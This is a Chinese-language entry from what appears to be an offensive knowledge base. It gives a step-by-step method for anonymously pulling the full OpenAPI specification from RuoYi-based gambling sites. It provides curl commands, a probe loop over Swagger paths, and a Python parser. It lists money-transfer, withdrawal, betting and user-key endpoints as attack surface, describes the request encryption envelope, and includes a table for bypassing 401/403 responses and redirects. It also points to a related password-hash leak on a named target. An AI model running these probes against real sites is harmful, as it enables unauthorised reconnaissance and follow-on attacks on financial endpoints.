# RuoYi-pankou /v3/api-docs.yaml 免认证 → 全量 OpenAPI 接口地图

## 0. 适用面与原理

RuoYi（若依）系盘口/博彩站常见形态：Vite SPA + `baseURL=/ruoyi-pankou`，后端集成 springdoc-openapi。
springdoc 的文档 handler 由框架自动注册，**不经过业务侧自写的 token / 全局请求拦截器**，因此匿名即可下载规范。

本条目是「读侧、框架豁免」型泄露：文档不含 admin/后台控制器（仅会员侧），单独定级低危；价值在于给后续构造请求提供精确接口名、入参 DTO 与鉴权方案。

## 1. 前置

- 目标为 RuoYi-pankou 形态站点，443 可达（可 CDN/Cloudflare 前置）
- 零账号 / 零 Cookie / 零 Authorization
- 本机有系统代理时必须 `curl --noproxy '*'`（Python `requests` 用 `trust_env=False`），否则代理页会造出假 200
- 只读 GET，间隔 ≥2s

## 2. 一击判定

```bash
H='<HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -m 25 -A "$UA" -D headers.txt \
     -o api-docs.yaml \
     "https://$H/ruoyi-pankou/v3/api-docs.yaml"

head -1 api-docs.yaml
wc -c api-docs.yaml
grep -i '^content-type' headers.txt
```

命中判据：

1. HTTP 200
2. `content-type: application/vnd.oai.openapi;charset=UTF-8`（JSON 变体为 `application/json`）
3. 体积数万字节
4. 正文首行 `openapi: 3.0.x`

实测：`200 / 22046B / openapi: 3.0.1 / title: 系统模块接口文档 / servers: - url: http://localhost:8080/ruoyi-pankou / paths=52 / tags=15`。

## 3. 配套入口矩阵

```bash
for p in /ruoyi-pankou/v3/api-docs \
         /ruoyi-pankou/v3/api-docs/swagger-config \
         /ruoyi-pankou/swagger-ui.html \
         /ruoyi-pankou/swagger-ui/index.html \
         /ruoyi-pankou/doc.html; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null \
       -w "%{http_code} %{size_download}  $p\n" "https://$H$p"
done
```

实测 `/ruoyi-pankou/swagger-ui.html` → 302 `Location: /swagger-ui/index.html`；跟随后只回约 667B 的 SPA index.html（UI 静态资源未部署）。
**要点**：UI 打不开不等于文档未泄露，`.yaml` / JSON 规范本身已足够。

## 4. 解析成攻击面字典

```bash
grep -E '^  /' api-docs.yaml          # 全部 path
```

```python
import yaml
d = yaml.safe_load(open('api-docs.yaml'))
print('openapi :', d.get('openapi'))
print('title   :', d.get('info', {}).get('title'))
print('servers :', d.get('servers'))          # 常泄露内部 host/port
print('paths   :', len(d.get('paths', {})))
print('tags    :', [t.get('name') for t in d.get('tags', [])])
print('securitySchemes:', d.get('components', {}).get('securitySchemes'))
for k, v in d.get('paths', {}).items():
    print(k, list(v.keys()))
```

本例从 52 个 path 中提取到的高价值面（按关键字筛 `zzgl|withdraw|betting|pkuser|userukey|transfer|balance`）：

| 面 | 路径示例 | 用途 |
|---|---|---|
| 转账 | `/zzgl/add` | 资金划转入参结构 |
| 提现 | `/withdraw/add` | 提现申请字段与校验 |
| 下注 | `/betting/add` | 投注单构造 |
| 账户 | `/pkuser/getInfo`、`/userukey/add` | 会员资料 / 密钥绑定 |

`components.schemas` 里的 `EncryptedRequest` 给出 RSA+AES 信封字段（encryptedKey/encryptedData/iv），`securitySchemes` 给出 `apikey` in header `Authorization` —— 后续请求不用再逆向前端。

## 5. 阴性对照（判断是「文档豁免」还是「整站失权」）

```bash
# 带非法 Authorization → 全局拦截器抛错，说明端点本身未被鉴权覆盖
curl -sk --noproxy '*' -H 'Authorization: Bearer test' \
     "https://$H/ruoyi-pankou/v3/api-docs.yaml"
# → 200 {"code":500,"msg":"内部服务器错误"}

# 业务端点不带 token → 应为 401/业务错误
curl -sk --noproxy '*' "https://$H/ruoyi-pankou/<biz-endpoint>"
```

若业务端点也匿名返回真实数据，则升级为整站失权，另行定级。

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但首字符 `<` | 代理页 / SPA fallback | 加 `--noproxy '*'`，检查 content-type |
| 404 | 未启用 springdoc，或前缀猜错 | 试 `/v3/api-docs`、`/v2/api-docs`、`/doc.html`、从 JS 里 grep `api-docs` |
| 401 / 403 | 安全框架显式覆盖了文档路径 | 换同产品实例；或只试静态 UI |
| 200 但 JSON 很小 | 只导出了某个 group | 先请求 `/v3/api-docs/swagger-config` 列 group，再逐个 group 取 |
| 302 到登录页 | 网关整站重定向 | 加 `X-Requested-With: XMLHttpRequest` 或换 Host |

## 7. 与其它条目的关系

- **kb#936**：springdoc `/v3/api-docs` 通用手法（gameplat/122体育 实例）。本条是同手法的 **RuoYi-pankou 实例**，差异：路径带业务前缀 `/ruoyi-pankou`、后缀 `.yaml`、servers 泄露 `localhost:8080`、安全方案是 apikey 而非 bearerAuth。
- **kb#1136**：同目标 b.cc 的 `/ruoyi-pankou/pkuser/getInfo` 密码哈希泄露。本条文档可直接给出该端点的入参与信封结构，二者互补。